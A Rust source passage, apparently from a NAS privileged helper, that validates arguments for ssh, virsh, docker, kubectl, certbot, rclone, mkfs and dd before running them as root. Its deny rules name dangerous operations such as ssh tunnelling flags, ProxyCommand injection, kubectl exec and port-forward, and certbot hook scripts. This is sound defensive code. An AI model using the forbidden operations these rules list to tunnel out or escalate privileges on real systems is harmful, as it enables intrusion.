    let Some(img) = image else {
        return invalid("docker run/create 缺少镜像引用");
    };
    if img.starts_with('-') || img.is_empty() || img.contains('\0') {
        return invalid("docker 镜像引用非法");
    }
    for cmd in &args[i..] {
        if cmd.contains('\0') {
            return invalid("容器命令参数包含 NUL");
        }
    }
    Ok(())
}

pub fn guard_virsh(args: &[String]) -> Result<(), PrivError> {
    if args.is_empty() || args[0] != "-c" {
        return invalid("virsh 必须首先指定 -c qemu:///system");
    }
    if args.get(1).map(String::as_str) != Some("qemu:///system") {
        return invalid("virsh 连接 URI 仅允许 qemu:///system（禁止远程 qemu+ssh 等）");
    }
    let sub = args.get(2).map(String::as_str).unwrap_or("");
    const SUBS: &[&str] = &[
        "domstate",
        "vncdisplay",
        "define",
        "undefine",
        "autostart",
        "start",
        "shutdown",
        "reboot",
        "destroy",
        "reset",
        "domid",
        "list",
        "dumpxml",
        "snapshot-list",
        "snapshot-create-as",
        "snapshot-delete",
        "snapshot-revert",
        "attach-device",
        "detach-device",
        "setvcpu",
        "setmem",
        "setmaxmem",
        "dominfo",
        "version",
    ];
    if !SUBS.contains(&sub) {
        return invalid(format!(
            "virsh 子命令 {sub} 不在白名单内（如 monitor/console/save 类已禁止）"
        ));
    }
    let xml_index = match sub {
        "define" => Some(3),
        "attach-device" | "detach-device" => Some(4),
        _ => None,
    };
    if let Some(idx) = xml_index {
        let xml = args.get(idx).map(String::as_str).unwrap_or("");
        if !clean_abs_path(xml)
            || !(xml.starts_with("/run/linas/") || xml.starts_with("/var/lib/linas/"))
            || !xml.ends_with(".xml")
        {
            return invalid(
                "virsh XML 文件必须位于 /run/linas/ 或 /var/lib/linas/ 下且以 .xml 结尾",
            );
        }
    }
    if !matches!(sub, "define" | "list" | "version") {
        let dom = args.get(3).map(String::as_str).unwrap_or("");
        if dom.starts_with('-')
            || dom.is_empty()
            || dom.len() > 128
            || !dom
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
        {
            return invalid("virsh 域名参数非法");
        }
    }
    for extra in &args[3..] {
        if extra == "--uri"
            || extra.starts_with("--uri=")
            || extra == "-c"
            || extra.starts_with("--connect")
        {
            return invalid("virsh 子命令参数中不允许重复指定连接 URI");
        }
    }
    let tail_flags: &[&str] = match sub {
        "undefine" => &["--nvram"],
        "autostart" => &["--disable"],
        "snapshot-list" => &["--name"],
        "snapshot-create-as" => &["--quiesce"],
        "attach-device" | "detach-device" => &["--config", "--live", "--persistent", "--current"],
        _ => &[],
    };
    if matches!(sub, "snapshot-delete" | "snapshot-create-as" | "snapshot-revert") {
        let snap = args.get(4).map(String::as_str).unwrap_or("");
        if snap.starts_with('-') || snap.is_empty() || snap.len() > 255 || snap.chars().any(|c| c.is_whitespace() || c.is_control()) {
            return invalid("virsh 快照名称参数非法");
        }
    }
    for extra in &args[4..] {
        if extra.starts_with('-') && !tail_flags.contains(&extra.as_str()) {
            return invalid(format!("virsh {sub} 不允许选项 {extra}"));
        }
    }
    Ok(())
}

fn safe_remote_token(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 1024
        && s.chars().all(|c| {
            c.is_ascii_alphanumeric()
                || matches!(c, '_' | '.' | '/' | ':' | '=' | '@' | '+' | '%' | '~' | '-')
        })
}

pub fn guard_ssh(args: &[String]) -> Result<(), PrivError> {
    const NOVAL_SHORT: &str = "46nq";
    const VAL_SHORT: &str = "iplo";
    let mut positionals: Vec<&str> = Vec::new();
    let mut i = 0usize;
    while i < args.len() {
        let a = &args[i];
        if positionals.is_empty() {
            if a.starts_with('-') && a != "-" {
                if a.starts_with('-') && !a.starts_with("--") && a.len() == 2 {
                    let ch = a.chars().nth(1).unwrap_or_default();
                    if VAL_SHORT.contains(ch) {
                        i += 1;
                        let Some(val) = args.get(i) else {
                            return invalid(format!("ssh {a} 缺少参数值"));
                        };
                        if ch == 'o' {
                            guard_ssh_option(val)?;
                        } else if ch == 'i' {
                            if !clean_abs_path(val)
                                || !(val.starts_with("/etc/linas/")
                                    || val.starts_with("/var/lib/linas/")
                                    || val.starts_with("/system-data/")
                                    || val.starts_with("/run/linas/"))
                            {
                                return invalid("ssh -i 私钥路径不在允许目录内");
                            }
                        } else if ch == 'p' {
                            let port = val.parse::<u32>().map_err(|_| {
                                PrivError::InvalidArgument("ssh -p 端口非法".into())
                            })?;
                            if !(1..=65535).contains(&port) {
                                return invalid("ssh -p 端口超出范围");
                            }
                        } else if ch == 'l' {
                            if !valid_linux_username(val) && val != "root" {
                                return invalid("ssh -l 用户名不合法");
                            }
                        }
                        i += 1;
                        continue;
                    } else if NOVAL_SHORT.contains(ch) {
                        i += 1;
                        continue;
                    } else {
                        return invalid(format!(
                            "ssh 选项 {a} 不在白名单内（禁止 -L/-R/-D/-W/-J/-F/-A 等）"
                        ));
                    }
                }
                return invalid(format!("ssh 选项格式不被允许: {a}"));
            }
            if !safe_ssh_destination(a) {
                return invalid("ssh 目标 [user@]host 不合法");
            }
            positionals.push(a.as_str());
            i += 1;
            continue;
        }
        // 远端命令参数：拒绝一切 shell 元字符与空白，远端仅允许执行 zfs 管理命令。
        if !safe_remote_token(a) {
            return invalid("ssh 远端命令参数包含 shell 元字符或非法字符");
        }
        positionals.push(a.as_str());
        i += 1;
    }
    if positionals.len() < 2 {
        return invalid("ssh 必须指定远端命令（禁止交互式 shell 登录）");
    }
    if positionals[1] != "zfs" {
        return invalid("ssh 远端命令仅允许执行 zfs");
    }
    let remote: Vec<String> = positionals[1..].iter().map(|s| s.to_string()).collect();
    guard_zfs(&remote[1..], true)?;
    Ok(())
}

fn safe_ssh_destination(dest: &str) -> bool {
    if dest.is_empty() || dest.starts_with('-') || dest.len() > 280 {
        return false;
    }
    let host_part = if let Some((u, h)) = dest.rsplit_once('@') {
        if u.is_empty()
            || !u
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.'))
        {
            return false;
        }
        h
    } else {
        dest
    };
    !host_part.is_empty()
        && host_part
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | ':' | '%'))
}

fn guard_ssh_option(opt: &str) -> Result<(), PrivError> {
    let Some((key, value)) = opt.split_once('=') else {
        return invalid("ssh -o 选项必须为 Key=Value 形式");
    };
    let k = key.to_ascii_lowercase();
    let v = value.to_ascii_lowercase();
    let ok = match k.as_str() {
        "batchmode" => matches!(v.as_str(), "yes" | "no"),
        "connecttimeout" => v
            .parse::<u32>()
            .map(|n| (1..=60).contains(&n))
            .unwrap_or(false),
        "identitiesonly" => v == "yes",
        "stricthostkeychecking" => v == "yes",
        "userknownhostsfile" => {
            clean_abs_path(value)
                && (value.starts_with("/etc/linas/")
                    || value.starts_with("/var/lib/linas/")
                    || value.starts_with("/system-data/")
                    || value == "/dev/null")
        }
        "globalknownhostsfile" => {
            value == "/dev/null" || (clean_abs_path(value) && value.starts_with("/etc/ssh/"))
        }
        "serveraliveinterval" => v.parse::<u32>().map(|n| n <= 60).unwrap_or(false),
        "serveralivecountmax" => v
            .parse::<u32>()
            .map(|n| (1..=10).contains(&n))
            .unwrap_or(false),
        "compression" => matches!(v.as_str(), "yes" | "no"),
        "loglevel" => matches!(v.as_str(), "quiet" | "fatal" | "error"),
        _ => false,
    };
    if ok {
        Ok(())
    } else {
        invalid(format!(
            "ssh -o 选项 {key} 或其值被安全策略拒绝（禁止 ProxyCommand/转发/关闭主机密钥校验）"
        ))
    }
}

pub fn guard_certbot(args: &[String]) -> Result<(), PrivError> {
    for a in args {
        let low = a.to_ascii_lowercase();
        for hook in [
            "hook",
            "--manual-auth",
            "--manual-cleanup",
            "--deploy-hook",
            "--pre-hook",
            "--post-hook",
            "-c=",
            "--config=",
        ] {
            if low == hook || low.starts_with(&format!("{hook}=")) {
                return invalid("certbot 禁止配置自定义 hook 脚本或外部配置文件");
            }
        }
        if a == "-c"
            || a == "--config"
            || a.starts_with("-c") && a.len() > 2 && !a.starts_with("--") && a.as_bytes()[2] == b'='
        {
            return invalid("certbot 禁止 -c/--config");
        }
        if let Some(dir) = a
            .strip_prefix("--config-dir=")
            .or_else(|| a.strip_prefix("--work-dir="))
            .or_else(|| a.strip_prefix("--logs-dir="))
        {
            if !(dir.starts_with("/etc/letsencrypt")
                || dir.starts_with("/var/lib/letsencrypt")
                || dir.starts_with("/var/log/letsencrypt"))
            {
                return invalid("certbot 目录参数必须位于 letsencrypt 默认目录内");
            }
        }
    }
    Ok(())
}

pub fn guard_k3s(args: &[String]) -> Result<(), PrivError> {
    if args.first().map(String::as_str) != Some("kubectl") {
        return invalid("k3s 透传仅允许 kubectl 子命令");
    }
    let rest = &args[1..];
    let mut i = 0usize;
    let mut sub: Option<&str> = None;
    while i < rest.len() {
        let a = rest[i].as_str();
        if a == "-n" || a == "--namespace" {
            i += 2;
            continue;
        }
        if let Some(ns) = a.strip_prefix("--namespace=") {
            if ns.is_empty() {
                return invalid("k3s kubectl namespace 为空");
            }
            i += 1;
            continue;
        }
        sub = Some(a);
        break;
    }
    let Some(s) = sub else {
        return invalid("k3s kubectl 缺少子命令");
    };
    if !matches!(
        s,
        "get" | "create" | "scale" | "delete" | "logs" | "version" | "cluster-info"
    ) {
        return invalid(format!(
            "k3s kubectl 子命令 {s} 不在白名单内（禁止 exec/cp/attach/port-forward/proxy）"
        ));
    }
    // 子命令内部参数禁止 kubeconfig/context 切换或外部配置路径。
    for a in &rest[i + 1..] {
        if a == "--kubeconfig"
            || a.starts_with("--kubeconfig=")
            || a.starts_with("--context")
            || a == "--token"
            || a.starts_with("--server")
        {
            return invalid("kubectl 不允许覆盖 kubeconfig/context/server");
        }
    }
    Ok(())
}

pub fn guard_rclone(args: &[String]) -> Result<(), PrivError> {
    const SUBS: &[&str] = &[
        "sync",
        "copy",
        "move",
        "lsd",
        "lsf",
        "ls",
        "lsjson",
        "size",
        "about",
        "mkdir",
        "rmdir",
        "deletefile",
        "check",
    ];
    let items = parse_opts(
        args,
        "",
        "",
        &["create-empty-src-dirs"],
        &[
            "config",
            "transfers",
            "checkers",
            "max-depth",
            "max-transfer",
            "bwlimit",
            "timeout",
            "contimeout",
        ],
    )?;
    for c in opt_values(&items, &["config"]) {
        let ok = clean_abs_path(c)
            && c.ends_with(".conf")
            && (c.starts_with("/system-data/")
                || c.starts_with("/var/lib/linas/")
                || c.starts_with("/run/linas/")
                || c.starts_with("/etc/linas/"));
        if !ok {
            return invalid("rclone --config 必须指向受控目录下的 .conf 文件");
        }
    }
    for n in opt_values(&items, &["transfers", "checkers"]) {
        if n.parse::<u32>()
            .map(|v| (1..=64).contains(&v))
            .unwrap_or(false)
            == false
        {
            return invalid("rclone --transfers/--checkers 数值不合法");
        }
    }
    let pos = positionals(&items);
    let Some(sub) = pos.first().copied() else {
        return invalid("rclone 缺少子命令");
    };
    if !SUBS.contains(&sub) {
        return invalid(format!("rclone 子命令 {sub} 不在白名单内"));
    }
    let targets = &pos[1..];
    if targets.is_empty() {
        return invalid("rclone 子命令缺少目标路径/远端");
    }
    for t in targets {
        if t.starts_with('-') || t.contains("..") || t.contains('\0') {
            return invalid("rclone 目标参数非法");
        }
        if t.contains(':') {
            // remote:path 形式：远端名仅允许字母数字-_ 与冒号分隔的路径
            let (remote, _path) = t.split_once(':').unwrap_or(("", ""));
            if remote.is_empty()
                || !remote
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
            {
                return invalid("rclone 远端名不合法");
            }
        } else {
            let local = t.split_once('?').map(|x| x.0).unwrap_or(t);
            if !(local.starts_with("/system-data/")
                || local.starts_with("/mnt/")
                || local.starts_with("/var/lib/linas/"))
            {
                return invalid("rclone 本地路径必须位于数据目录内");
            }
        }
    }
    Ok(())
}

pub fn guard_mkfs_or_wipefs(program: &str, args: &[String]) -> Result<(), PrivError> {
    match program {
        "mkfs.ext4" => {
            let items = parse_opts(args, "Fq", "LN", &["force"], &["label"])?;
            check_single_device(&positionals(&items), "mkfs.ext4")?;
            Ok(())
        }
        "mkfs.xfs" => {
            let items = parse_opts(args, "f", "L", &[], &["label"])?;
            check_single_device(&positionals(&items), "mkfs.xfs")?;
            Ok(())
        }
        "mkfs.exfat" => {
            let items = parse_opts(args, "q", "n", &[], &[])?;
            check_single_device(&positionals(&items), "mkfs.exfat")?;
            Ok(())
        }
        "mkfs.ntfs" => {
            let items = parse_opts(args, "FQf", "L", &[], &[])?;
            check_single_device(&positionals(&items), "mkfs.ntfs")?;
            Ok(())
        }
        "mkfs.btrfs" => {
            let items = parse_opts(args, "f", "L", &[], &[])?;
            check_single_device(&positionals(&items), "mkfs.btrfs")?;
            Ok(())
        }
        "wipefs" => {
            let items = parse_opts(args, "af", "", &["all", "force"], &[])?;
            check_single_device(&positionals(&items), "wipefs")?;
            Ok(())
        }
        _ => Ok(()),
    }
}

fn check_single_device(pos: &[&str], prog: &str) -> Result<(), PrivError> {
    if pos.len() != 1 || !pos[0].starts_with("/dev/") || !clean_abs_path(pos[0]) {
        return invalid(format!(
            "{prog} 必须恰好指定一个 /dev/ 目标块设备（格式化标签不得当作设备位）"
        ));
    }
    let name = pos[0].trim_start_matches("/dev/");
    if name.is_empty()
        || name.contains('/')
        || name.contains("..")
        || !name.chars().all(|c| c.is_ascii_alphanumeric())
    {
        return invalid(format!("{prog} 目标设备名不合法"));
    }
    Ok(())
}

/// 通用入口程序守卫主函数（含参数基本规模校验）。
pub fn guard_program(program: &str, args: &[String]) -> Result<(), PrivError> {
    if !ALLOWED_PROGRAMS.contains(&program) {
        return invalid(format!("程序 {program} 不在允许列表中"));
    }
    let max_args = if program == "systemd-run" { 128 } else { 64 };
    let max_len = if program == "systemd-run" {
        16384
    } else {
        4096
    };
    if args.len() > max_args
        || args
            .iter()
            .any(|arg| arg.len() > max_len || arg.contains('\0'))
    {
        return invalid("命令参数不合法（数量、长度或 NUL 超限）");
    }
    match program {
        "curl" => return guard_curl(args),
        "rclone" => return guard_rclone(args),
        "k3s" => return guard_k3s(args),
        "certbot" => return guard_certbot(args),
        "useradd" | "usermod" | "userdel" | "chpasswd" => return guard_account(program, args),
        "setfacl" => return guard_setfacl(args),
        "systemctl" => return guard_systemctl(args),
        "systemd-run" => return guard_systemd_run(args),
        "mount" | "umount" => return guard_mount(program, args),
        "smartctl" => return guard_smartctl(args),
        "ipmitool" => return guard_ipmitool(args),
        "zfs" => return guard_zfs(args, false),
        "zpool" => return guard_zpool(args),
        "dd" => return guard_dd(args),
        "mkfs.ext4" | "mkfs.btrfs" | "mkfs.xfs" | "mkfs.exfat" | "mkfs.ntfs" | "wipefs" => {
            return guard_mkfs_or_wipefs(program, args);
        }
        _ => {}
    }

    if program == "chattr" {
        let mut has_flag = false;
        let mut path_count = 0usize;
        for arg in args {
            let is_attr = matches!(arg.as_str(), "-R" | "+i" | "-i" | "=i" | "+ai" | "-ai")
                || (arg.starts_with('+') && arg[1..].chars().all(|c| c == 'i') && arg.len() > 1);
            if !is_attr {
                if !allowed_mutable_path(arg) {
                    return invalid(format!("chattr 路径 {arg} 不在允许范围"));
                }
                path_count += 1;
            } else {
                has_flag = true;
            }
        }
        if !has_flag || path_count == 0 {
            return invalid("chattr 必须包含属性标志与至少一个受控路径");
        }
        return Ok(());
    }

    if matches!(
        program,
        "rm" | "mv" | "cp" | "ln" | "chown" | "chmod" | "mkdir" | "test"
    ) {
        return guard_file_op(program, args);
    }

    Ok(())
}

/// `ExecutePipeline` 逐阶段校验（命令白名单 + 位置约束 + 参数守卫）。
pub fn guard_pipeline_stages(stages: &[(String, Vec<String>)]) -> Result<(), PrivError> {
    let n = stages.len();
    if !(2..=4).contains(&n) {
        return invalid("管道必须包含 2–4 个阶段");
    }
    for (i, (program, args)) in stages.iter().enumerate() {
        if args.len() > 64 || args.iter().any(|a| a.len() > 4096 || a.contains('\0')) {
            return invalid("管道阶段参数不合法");
        }
        if i == 0 {
            match program.as_str() {
                "zfs" => {
                    if args.first().map(String::as_str) != Some("send") {
                        return invalid("管道首阶段 zfs 仅允许 send");
                    }
                    guard_zfs(args, false)?;
                }
                "dd" => guard_pipeline_dd_read(args)?,
                _ => return invalid(format!("管道首阶段不允许程序 {program}（tar 等已移除）")),
            }
        } else if i + 1 == n {
            match program.as_str() {
                "zfs" => {
                    if !matches!(args.first().map(String::as_str), Some("receive" | "recv")) {
                        return invalid("管道末阶段 zfs 仅允许 receive/recv");
                    }
                    guard_zfs(args, true)?;
                }
                "sha256sum" => {
                    if !args.is_empty() {
                        return invalid("sha256sum 管道末阶段不允许附加文件参数（仅计算 stdin）");
                    }
                }
                _ => return invalid(format!("管道末阶段不允许程序 {program}")),
            }
        } else {
            if program != "pv" {
                return invalid(format!("管道中间阶段仅允许 pv，实际为 {program}"));
            }
            guard_pv(args)?;
        }
    }
    Ok(())
}

pub(crate) fn guard_pv(args: &[String]) -> Result<(), PrivError> {
    let items = parse_opts(args, "q", "L", &["quiet"], &["rate-limit"])?;
    if !positionals(&items).is_empty() {
        return invalid("pv 不允许位置参数（禁止指定输出文件）");
    }
    for r in opt_values(&items, &["L", "rate-limit"]) {
        let digits = r.trim_end_matches(|c: char| c.is_ascii_alphabetic());
        if digits.is_empty() || !digits.parse::<u64>().map(|v| v > 0).unwrap_or(false) {
            return invalid("pv -L 限速值不合法");
        }
    }
    Ok(())
}

fn guard_pipeline_dd_read(args: &[String]) -> Result<(), PrivError> {
    let mut if_seen = false;
    for a in args {
        if let Some(v) = a.strip_prefix("if=") {
            if !clean_abs_path(v) || !(v.starts_with("/dev/") || v.starts_with("/system-data/")) {
                return invalid("管道 dd if= 来源非法");
            }
            if_seen = true;
        } else if a.starts_with("of=") {
            return invalid("管道首阶段 dd 禁止 of= 输出文件参数（数据必须输出到 stdout）");
        } else if let Some(v) = a.strip_prefix("bs=") {
            let digits = v.trim_end_matches(['K', 'M', 'G']);
            if digits.is_empty()
                || !digits.chars().all(|c| c.is_ascii_digit())
                || v.len() != digits.len() && !v.ends_with(['K', 'M', 'G'])
            {
                return invalid("管道 dd bs 数值非法");
            }
        } else if let Some(v) = a.strip_prefix("count=").or_else(|| a.strip_prefix("skip=")) {
            if v.is_empty() || !v.chars().all(|c| c.is_ascii_digit()) {
                return invalid("管道 dd count/skip 数值非法");
            }
        } else if !matches!(
            a.as_str(),
            "iflag=count_bytes" | "iflag=direct" | "status=none"
        ) {
            return invalid(format!("管道 dd 参数 {a} 不在白名单内"));
        }
    }
    if !if_seen {
        return invalid("管道 dd 缺少 if=");
    }
    Ok(())
}

// ---------------------------------------------------------------------------
// WriteFile 路径与内容策略（纯函数，真正落盘在 lib.rs 中防 symlink/TOCTOU）
// ---------------------------------------------------------------------------

/// 目录型配置前缀（写入对象必须是其下的具体文件，不能直接写前缀目录本身）。
const DIR_WRITE_PREFIXES: &[&str] = &[
    "/etc/linas/",
    "/etc/nut/",
    "/etc/netatalk/",
    "/etc/systemd/network/",
    "/etc/nginx/",
    "/etc/samba/linas/",
    "/etc/exports.d/",
    "/etc/wireguard/",
    "/etc/ssh/sshd_config.d/",
    "/etc/ssh/authorized_keys.d/",
    "/etc/sysctl.d/",
    "/var/lib/linas-samba/",
    "/etc/target/",
    "/etc/mdadm/",
    "/etc/letsencrypt/",
    "/var/www/linas-acme/",
    "/etc/wpa_supplicant/",
    "/run/linas/",
    "/etc/systemd/resolved.conf.d/",
    "/etc/nfs.conf.d/",
];

/// 精确到单个文件的允许写入列表。移除宽泛的 `/etc/systemd/system/` 与 `/etc/sudoers.d/`：
/// 仅放行 `linasd` 实际管理的两个 unit 文件，杜绝写入任意新 systemd 服务获得持久 root。
const EXACT_WRITE_PATHS: &[&str] = &[
    "/etc/systemd/system/linas-remote-relay.service",
    "/etc/systemd/system/linas-rsyncd.service",
    "/etc/hostname",
    "/etc/hosts",
    "/etc/resolv.conf",
    "/etc/nftables.conf",
    "/etc/minidlna.conf",
    "/etc/smartd.conf",
];

/// `/etc/nut/` 已在 allowed_mutable_path 中；此处仅为单文件 `/etc/smartd.conf` 补充 chown/chmod（不含 rm/cp/mv）。
fn allowed_config_chmod_path(path: &str) -> bool {
    clean_abs_path(path) && path == "/etc/smartd.conf"
}

fn valid_bdf(s: &str) -> bool {
    // PCI BDF 形如 0000:03:00.0（domain:bus:slot.function）
    let parts: Vec<&str> = s.split([':', '.']).collect();
    parts.len() == 4
        && parts[0].len() == 4
        && parts[0].chars().all(|c| c.is_ascii_hexdigit())
        && parts[1].len() == 2
        && parts[1].chars().all(|c| c.is_ascii_hexdigit())
        && parts[2].len() == 2
        && parts[2].chars().all(|c| c.is_ascii_hexdigit())
        && parts[3].len() == 1
        && parts[3].chars().all(|c| c.is_ascii_hexdigit())
}

/// 校验路径类别：返回 `true` 表示 sysfs 属性（必须直接覆写，不能用 rename 原子替换）。
pub fn validate_write_request(path: &str, content: &str, mode: u32) -> Result<bool, PrivError> {
    if !clean_abs_path(path) || path.contains("..") || path == "/" {
        return invalid("写入路径不是合法绝对路径或包含非法片段");
    }
    if content.len() > 4 * 1024 * 1024 {
        return invalid("配置文件过大（>4 MiB）");
    }
    if !matches!(mode, 0o600 | 0o640 | 0o644 | 0o660 | 0o755) {
        return invalid("文件权限模式不合法");
    }

    if path.starts_with("/sys/") {
        return validate_sysfs_write(path, content).map(|_| true);
    }

    let dir_ok = DIR_WRITE_PREFIXES
        .iter()
        .any(|p| path.starts_with(p) && path.len() > p.len());
    let exact_ok = EXACT_WRITE_PATHS.contains(&path);
    if !dir_ok && !exact_ok {
        return invalid("写入路径不在允许范围");
    }
    Ok(false)
}

fn validate_sysfs_write(path: &str, content: &str) -> Result<(), PrivError> {
    if let Some(rest) = path.strip_prefix("/sys/class/hwmon/") {
        let parts: Vec<&str> = rest.split('/').collect();
        if parts.len() != 2 {
            return invalid("PWM 路径层级不合法");
        }
        let chip_ok = parts[0]
            .strip_prefix("hwmon")
            .is_some_and(|n| !n.is_empty() && n.chars().all(|c| c.is_ascii_digit()));
        let fan_name = parts[1];
        let fan_ok = fan_name.strip_prefix("pwm").is_some_and(|n| {
            let digits = n.strip_suffix("_enable").unwrap_or(n);
            !digits.is_empty() && digits.chars().all(|c| c.is_ascii_digit())
        });
        let max_val: u32 = if fan_name.ends_with("_enable") {
            4
        } else {
            255
        };
        let val_ok = content
            .trim()
            .parse::<u32>()
            .map(|v| v <= max_val)
            .unwrap_or(false);
        if !chip_ok || !fan_ok || !val_ok {
            return invalid("PWM 路径或数值不合法");
        }
        return Ok(());
    }
    if let Some(rest) = path.strip_prefix("/sys/class/enclosure/") {
        let parts: Vec<&str> = rest.split('/').collect();
        // <enc>/device/slot/<slot>/locate（或 slot 目录下其它安全 locate 节点）
        if parts.len() < 5 || parts.last().copied() != Some("locate") {
            return invalid("Enclosure 定位灯路径不合法");
        }
        let bad_seg = |s: &str| {
            s.is_empty()
                || s == "."
                || s == ".."
                || !s
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | ':'))
        };
        if parts[..parts.len() - 1].iter().any(|s| bad_seg(s)) {
            return invalid("Enclosure 路径段包含非法字符");
        }
        if !matches!(content.trim(), "0" | "1") {
            return invalid("定位灯值仅允许 0 或 1");
        }
        return Ok(());
    }
    if let Some(rest) = path.strip_prefix("/sys/bus/pci/") {
        if let Some(dev_rest) = rest.strip_prefix("devices/") {
            let Some((bdf, leaf)) = dev_rest.split_once('/') else {
                return invalid("PCI 设备路径不合法");
            };
            let leaf_ok = matches!(leaf, "driver_override" | "driver/unbind");
            if !valid_bdf(bdf) || !leaf_ok {
                return invalid("PCI 设备写入路径仅允许 driver_override 与 driver/unbind");
            }
            let v = content.trim();
            if !v.is_empty() && v != bdf {
                return invalid("PCI 写入值必须与目标设备 BDF 一致");
            }
            return Ok(());
        }
        if let Some(drv_rest) = rest.strip_prefix("drivers/") {
            let Some((drv, leaf)) = drv_rest.split_once('/') else {
                return invalid("PCI 驱动路径不合法");
            };
            if leaf != "bind"
                || drv.is_empty()
                || !drv
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
            {
                return invalid("PCI 驱动 bind 路径不合法");
            }
            if !valid_bdf(content.trim()) {
                return invalid("PCI 驱动 bind 内容必须是合法 BDF 地址");
            }
            return Ok(());
        }
    }
    invalid("sysfs 写入路径不在白名单内")
}

pub fn validate_timezone_name(timezone: &str) -> Result<(), PrivError> {
    if timezone.is_empty()
        || timezone.len() > 64
        || timezone.starts_with('/')
        || timezone.contains("..")
        || timezone.contains('\\')
        || timezone.contains('\0')
        || timezone.split('/').any(|seg| seg.is_empty())
    {
        return invalid("时区名称非法");
    }
    Ok(())
}

pub fn validate_ntp_servers(servers: &[String]) -> Result<(), PrivError> {
    use std::net::IpAddr;
    if servers.is_empty() || servers.len() > 4 {
        return invalid("NTP 服务器数量必须为 1–4 个");
    }
    let mut all_loopback = true;
    for server in servers {
        let is_ip = server.parse::<IpAddr>().ok();
        let is_hostname = is_ip.is_none() && valid_ntp_hostname(server);
        if is_ip.is_none() && !is_hostname {
            return invalid("NTP 服务器必须是纯 IP 地址或域名");
        }
        if let Some(ip) = is_ip {
            if !ip.is_loopback() {
                all_loopback = false;
            }
        } else if !matches!(
            server.to_ascii_lowercase().as_str(),
            "localhost" | "localhost.localdomain"
        ) {
            all_loopback = false;
        }
    }
    if all_loopback {
        return invalid("NTP 服务器不能全部为本机地址");
    }
    Ok(())
}

fn valid_ntp_hostname(value: &str) -> bool {
    if value.is_empty() || value.len() > 253 || !value.contains('.') {
        return false;
    }
    if value
        .bytes()
        .any(|b| !(b.is_ascii_alphanumeric() || b == b'-' || b == b'.'))
    {
        return false;
    }
    let labels: Vec<&str> = value.split('.').collect();
    if labels.iter().any(|label| {
        label.is_empty() || label.len() > 63 || label.starts_with('-') || label.ends_with('-')
    }) {
        return false;
    }
    labels
        .last()
        .is_some_and(|tld| tld.len() >= 2 && tld.bytes().all(|b| b.is_ascii_alphabetic()))
}

pub fn parse_tracking(output: &str) -> (Option<String>, Option<f64>, Option<String>) {
    let mut leap = None;
    let mut offset = None;
    let mut ref_time = None;
    for line in output.lines() {
        let Some((key, value)) = line.split_once(':') else {
            continue;
        };
        let value = value.trim();
        match key.trim() {
            "Leap status" => leap = Some(value.to_string()),
            "System time" => {
                let number = value
                    .split_whitespace()
                    .next()
                    .and_then(|v| v.parse::<f64>().ok());
                offset = number.map(|v| if value.contains("slow of") { -v } else { v });
            }
            "Ref time (UTC)" => ref_time = Some(value.to_string()),
            _ => {}
        }
    }
    (leap, offset, ref_time)
}

pub fn parse_sources(output: &str) -> (i64, i64) {
    let mut total = 0;
    let mut reachable = 0;
    for line in output.lines() {
        let tokens: Vec<&str> = line.split_whitespace().collect();
        if tokens.first().is_some_and(|token| token.starts_with('^')) {
            total += 1;
            if tokens.get(4).is_some_and(|reach| *reach != "0") {
                reachable += 1;
            }
        }
    }
    (total, reachable)
}

pub fn truncate(text: &str, max: usize) -> String {
    text.chars().take(max).collect()
}

#[allow(dead_code)]
fn _assert_path_send(_: &Path) {}

// ---------------------------------------------------------------------------
// 单元测试（纯策略，跨平台可执行）
// ---------------------------------------------------------------------------

/// Docker 领域 D-Bus 方法专用守卫：复用子命令/run/compose 安全规则，拒绝全局远端连接参数。
pub fn validate_docker_domain(argv: &[String]) -> Result<(), PrivError> {
    if argv.len() > 128 || argv.iter().any(|a| a.len() > 32 * 1024 || a.contains('\0')) {
        return invalid("docker 参数数量、长度或 NUL 超限");
    }
    guard_docker(argv)?;
    if argv.first().map(String::as_str) == Some("logs") {
        for pair in argv.windows(2) {
            if pair[0] == "--tail" && !pair[1].chars().all(|c| c.is_ascii_digit()) {
                return invalid("docker logs --tail 必须为非负整数");
            }
        }
    }
    Ok(())
}

/// Virsh 领域 D-Bus 方法专用守卫：入参不含 `-c` 连接参数，特权端固定注入 `qemu:///system`。
pub fn validate_virsh_domain(sub_args: &[String]) -> Result<Vec<String>, PrivError> {
    if sub_args.is_empty()
        || sub_args.len() > 32
        || sub_args.iter().any(|a| a.len() > 4096 || a.contains('\0') || a.starts_with("--connect"))
    {
        return invalid("virsh 参数不合法");
    }
    let mut full = vec!["-c".to_string(), "qemu:///system".to_string()];
    full.extend(sub_args.iter().cloned());
    guard_virsh(&full)?;
    Ok(full)
}

fn clean_ssh_key_or_kh_path(path: &str) -> bool {
    clean_abs_path(path)
        && path != "/dev/null"
        && !path.ends_with('/')
        && (path.starts_with("/etc/linas/")
            || path.starts_with("/system-data/")
            || path.starts_with("/var/lib/linas/")
            || path.starts_with("/run/linas/"))
}

/// 复制链路 SSH 参数由特权端按结构化字段拼出固定白名单选项，杜绝 `-o ProxyCommand` 等注入。
pub fn build_replication_ssh_argv(
    host: &str,
    port: i64,
    user: &str,
    key_path: &str,
    known_hosts: &str,
    remote_zfs_args: &[String],
) -> Result<Vec<String>, PrivError> {
    if !(1..=65535).contains(&port)
        || host.is_empty()
        || host.len() > 255
        || host.starts_with('-')
        || host.contains('@')
        || !host.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | ':' | '%'))
        || !clean_ssh_key_or_kh_path(key_path)
        || !clean_ssh_key_or_kh_path(known_hosts)
        || remote_zfs_args.first().map(String::as_str) != Some("zfs")
        || !matches!(
            remote_zfs_args.get(1).map(String::as_str).unwrap_or(""),
            "list" | "get" | "create" | "send" | "receive" | "recv"
        )
    {
        return invalid("复制 SSH 站点参数或远端命令不合法");
    }
    let dest = format!("{user}@{host}");
    if !safe_ssh_destination(&dest) {
        return invalid("复制 SSH 目标用户或主机格式不合法");
    }
    let mut full = vec![
        "-i".to_string(),
        key_path.to_string(),
        "-p".to_string(),
        port.to_string(),
        "-o".to_string(),
        "IdentitiesOnly=yes".to_string(),
        "-o".to_string(),
